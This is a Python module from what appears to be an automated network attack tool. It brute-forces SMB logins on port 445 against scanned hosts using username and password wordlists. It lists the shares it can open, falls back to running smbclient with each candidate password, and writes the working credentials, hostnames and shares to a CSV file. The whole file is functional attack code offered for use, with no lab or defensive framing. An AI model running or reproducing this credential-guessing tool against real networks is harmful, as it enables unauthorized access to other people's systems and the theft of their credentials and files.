"""
smb_connector.py - This script performs a brute force attack on SMB services (port 445) to find accessible shares using various user credentials. It logs the results of successful connections.
"""
import os
import threading
import logging
import time
from subprocess import Popen, PIPE
from rich.console import Console
from rich.progress import Progress, BarColumn, TextColumn, SpinnerColumn
from smb.SMBConnection import SMBConnection
from queue import Queue
from shared import SharedData
from logger import Logger
from actions.connector_utils import CredentialChecker
from actions.credential_engine import load_active_wordlists, run_credential_attempts

# Configure the logger
logger = Logger(name="smb_connector.py", level=logging.DEBUG)

# Define the necessary global variables
b_class = "SMBBruteforce"
b_module = "smb_connector"
b_status = "brute_force_smb"
b_port = 445
b_parent = None

# List of generic shares to ignore
IGNORED_SHARES = {'print$', 'ADMIN$', 'IPC$', 'C$', 'D$', 'E$', 'F$'}

class SMBBruteforce:
    """
    Class to handle the SMB brute force process.
    """
    def __init__(self, shared_data):
        self.shared_data = shared_data
        self.smb_connector = SMBConnector(shared_data)
        logger.info("SMBConnector initialized.")

    def bruteforce_smb(self, ip, port):
        """
        Run the SMB brute force attack on the given IP and port.
        """
        return self.smb_connector.run_bruteforce(ip, port)
    
    def execute(self, ip, port, row, status_key):
        """
        Execute the brute force attack and update status.
        Optimization: Skip bruteforce if valid credentials already exist for this host.
        """
        logger.info(f"Executing SMBBruteforce on {ip}:{port}...")
        
        # Check if we already have valid credentials for this host
        existing_creds = CredentialChecker.check_existing_credentials(
            self.shared_data.smbfile, ip
        )
        if existing_creds:
            logger.info(f"SMB credentials already exist for {ip} - verifying instead of bruteforcing...")
            # Verify credentials still work
            if self._verify_credentials(ip, existing_creds):
                logger.success(f"Existing SMB credentials verified for {ip}: {len(existing_creds)} account(s)")
                return 'success'
            else:
                logger.warning(f"Existing credentials for {ip} no longer valid, will re-bruteforce")
        
        self.shared_data.ragnarorch_status = "SMBBruteforce"
        success, results = self.bruteforce_smb(ip, port)
        return 'success' if success else 'failed'
    
    def _verify_credentials(self, ip, credentials):
        """Verify that existing credentials still work (quick check)."""
        for user, password in credentials:
            shares = self.smb_connector.smb_connect(ip, user, password)
            if shares:  # If we got any accessible shares, credentials are valid
                logger.debug(f"Verified SMB credential for {ip}: {user}")
                return True
        return False

class SMBConnector:
    """
    Class to manage the connection attempts and store the results.
    """
    def __init__(self, shared_data):
        self.shared_data = shared_data

        # self.scan is (re)built by load_scan_file() before every use, so it is
        # not built here. That keeps pandas off the startup path: the connector
        # is instantiated at boot by the orchestrator, but pandas is only imported
        # when an attack action actually runs (saves ~44 MB RSS; measured 111MB->67MB startup on this box).
        self.scan = None

        self.users, self.passwords = load_active_wordlists(shared_data)

        self.lock = threading.RLock()
        self.smbfile = shared_data.smbfile
        # If the file doesn't exist, it will be created
        if not os.path.exists(self.smbfile):
            logger.info(f"File {self.smbfile} does not exist. Creating...")
            with open(self.smbfile, "w") as f:
                f.write("MAC Address,IP Address,Hostname,Share,User,Password,Port\n")
        self.results = []  # List to store results temporarily
        self._pending_results = []
        self.queue = Queue()
        self.console = Console()

    def load_scan_file(self):
        """
        Load from SQLite database and filter for SMB ports.
        """
        import pandas as pd  # lazy: keeps ~44MB pandas out of RAM until an attack action runs
        data = self.shared_data.read_data()
        self.scan = pd.DataFrame(data)
        if "Ports" not in self.scan.columns:
            self.scan["Ports"] = None
        self.scan = self.scan[self.scan["Ports"].str.contains("445", na=False)]

    def smb_connect(self, adresse_ip, user, password):
        """
        Attempt to connect to an SMB service using the given credentials.
        """
        conn = SMBConnection(user, password, "Bjorn", "Target", use_ntlm_v2=True)
        try:
            conn.connect(adresse_ip, 445)
            shares = conn.listShares()
            accessible_shares = []
            for share in shares:
                if share.isSpecial or share.isTemporary or share.name in IGNORED_SHARES:
                    continue
                try:
                    conn.listPath(share.name, '/')
                    accessible_shares.append(share.name)
                    logger.info(f"Access to share {share.name} successful on {adresse_ip} with user '{user}'")
                except Exception as e:
                    logger.error(f"Error accessing share {share.name} on {adresse_ip} with user '{user}': {e}")
            conn.close()
            return accessible_shares
        except Exception as e:
            return []

    def smbclient_l(self, adresse_ip, user, password):
        """
        Attempt to list shares using smbclient -L command.
        """
        command = ['smbclient', '-L', str(adresse_ip), '-U', f'{user}%{password}']
        try:
            process = Popen(command, stdout=PIPE, stderr=PIPE)
            try:
                stdout, stderr = process.communicate(timeout=30)
            except Exception:
                process.kill()
                process.communicate()
                return []
            if b"Sharename" in stdout:
                logger.info(f"Successful authentication for {adresse_ip} with user '{user}' & password '{password}' using smbclient -L") 
                logger.info(stdout.decode(errors="replace"))
                shares = self.parse_shares(stdout.decode(errors="replace"))
                return shares
            else:
                logger.error(f"Failed authentication for {adresse_ip} with user '{user}' & password '{password}' using smbclient -L")
                return []
        except Exception as e:
            logger.error(f"Error executing smbclient for {adresse_ip}: {e}")
            return []

    def parse_shares(self, smbclient_output):
        """
        Parse the output of smbclient -L to get the list of shares.
        """
        shares = []
        lines = smbclient_output.splitlines()
        for line in lines:
            if line.strip() and not line.startswith("Sharename") and not line.startswith("---------"):
                parts = line.split()
                if parts and parts[0] not in IGNORED_SHARES:
                    shares.append(parts[0])
        return shares

    def _record_success(self, mac_address, adresse_ip, hostname, user, password, port, shares):
        with self.lock:
            for share in shares:
                if share not in IGNORED_SHARES:
                    entry = [mac_address, adresse_ip, hostname, share, user, password, port]
                    self.results.append(entry)
                    self._pending_results.append(entry)
                    logger.success(f"Found credentials for IP: {adresse_ip} | User: {user} | Share: {share}")
            self.save_results()
            self.removeduplicates()

    def run_bruteforce(self, adresse_ip, port):
        self.load_scan_file()  # Reload the scan file to get the latest IPs and ports

        rows = self.scan[self.scan['IPs'] == adresse_ip]
        if rows.empty:
            logger.warning(f"IP {adresse_ip} not present in scan cache; skipping SMB bruteforce")
            return False, []
        mac_address = rows['MAC Address'].values[0]
        hostname = rows['Hostnames'].values[0]

        self.results = []
        self._pending_results = []
        self.users, self.passwords = load_active_wordlists(self.shared_data)

        def direct_attempt(user, password):
            shares = self.smb_connect(adresse_ip, user, password)
            return bool(shares), shares

        first = run_credential_attempts(
            self.shared_data,
            "smb",
            adresse_ip,
            self.users,
            self.passwords,
            direct_attempt,
            on_success=lambda user, password, shares: self._record_success(
                mac_address, adresse_ip, hostname, user, password, port, shares
            ),
            stop_on_first_success=False,
            log=logger,
        )
        success = bool(first.get("success"))

        # If no success with direct SMB connection, try smbclient -L
        if not success:
            logger.info(f"No successful authentication with direct SMB connection. Trying smbclient -L for {adresse_ip}")
            timewait = 0.0
            try:
                timewait = float(getattr(self.shared_data, "timewait_smb", 0) or 0)
            except (TypeError, ValueError):
                timewait = 0.0

            def fallback_attempt(user, password):
                shares = self.smbclient_l(adresse_ip, user, password)
                if timewait > 0:
                    time.sleep(timewait)
                return bool(shares), shares

            second = run_credential_attempts(
                self.shared_data,
                "smb_smbclient",
                adresse_ip,
                self.users,
                self.passwords,
                fallback_attempt,
                on_success=lambda user, password, shares: self._record_success(
                    mac_address, adresse_ip, hostname, user, password, port, shares
                ),
                stop_on_first_success=False,
                log=logger,
            )
            success = bool(second.get("success"))

        with self.lock:
            self.save_results()
            self.removeduplicates()
            results = list(self.results)
        return success, results  # Return True and the list of successes if at least one attempt was successful

    def save_results(self):
        """
        Save the results of successful connection attempts to a CSV file.
        """
        import pandas as pd  # lazy: keeps ~44MB pandas out of RAM until an attack action runs
        if not self._pending_results:
            return
        df = pd.DataFrame(self._pending_results, columns=['MAC Address', 'IP Address', 'Hostname', 'Share', 'User', 'Password', 'Port'])
        df.to_csv(self.smbfile, index=False, mode='a', header=not os.path.exists(self.smbfile))
        self._pending_results.clear()

    def removeduplicates(self):
        """
        Remove duplicate entries from the results CSV file.
        """
        import pandas as pd  # lazy: keeps ~44MB pandas out of RAM until an attack action runs
        df = pd.read_csv(self.smbfile)
        df.drop_duplicates(inplace=True)
        df.to_csv(self.smbfile, index=False)

if __name__ == "__main__":
    shared_data = SharedData()
    try:
        smb_bruteforce = SMBBruteforce(shared_data)
        logger.info("[bold green]Starting SMB brute force attack on port 445[/bold green]")
        
        # Load the netkb file and get the IPs to scan
        ips_to_scan = shared_data.read_data()
        
        # Execute the brute force on each IP
        for row in ips_to_scan:
            ip = row["IPs"]
            smb_bruteforce.execute(ip, b_port, row, b_status)
        
        logger.info(f"Total number of successful attempts: {len(smb_bruteforce.smb_connector.results)}")
        exit(len(smb_bruteforce.smb_connector.results))
    except Exception as e:
        logger.error(f"Error: {e}")
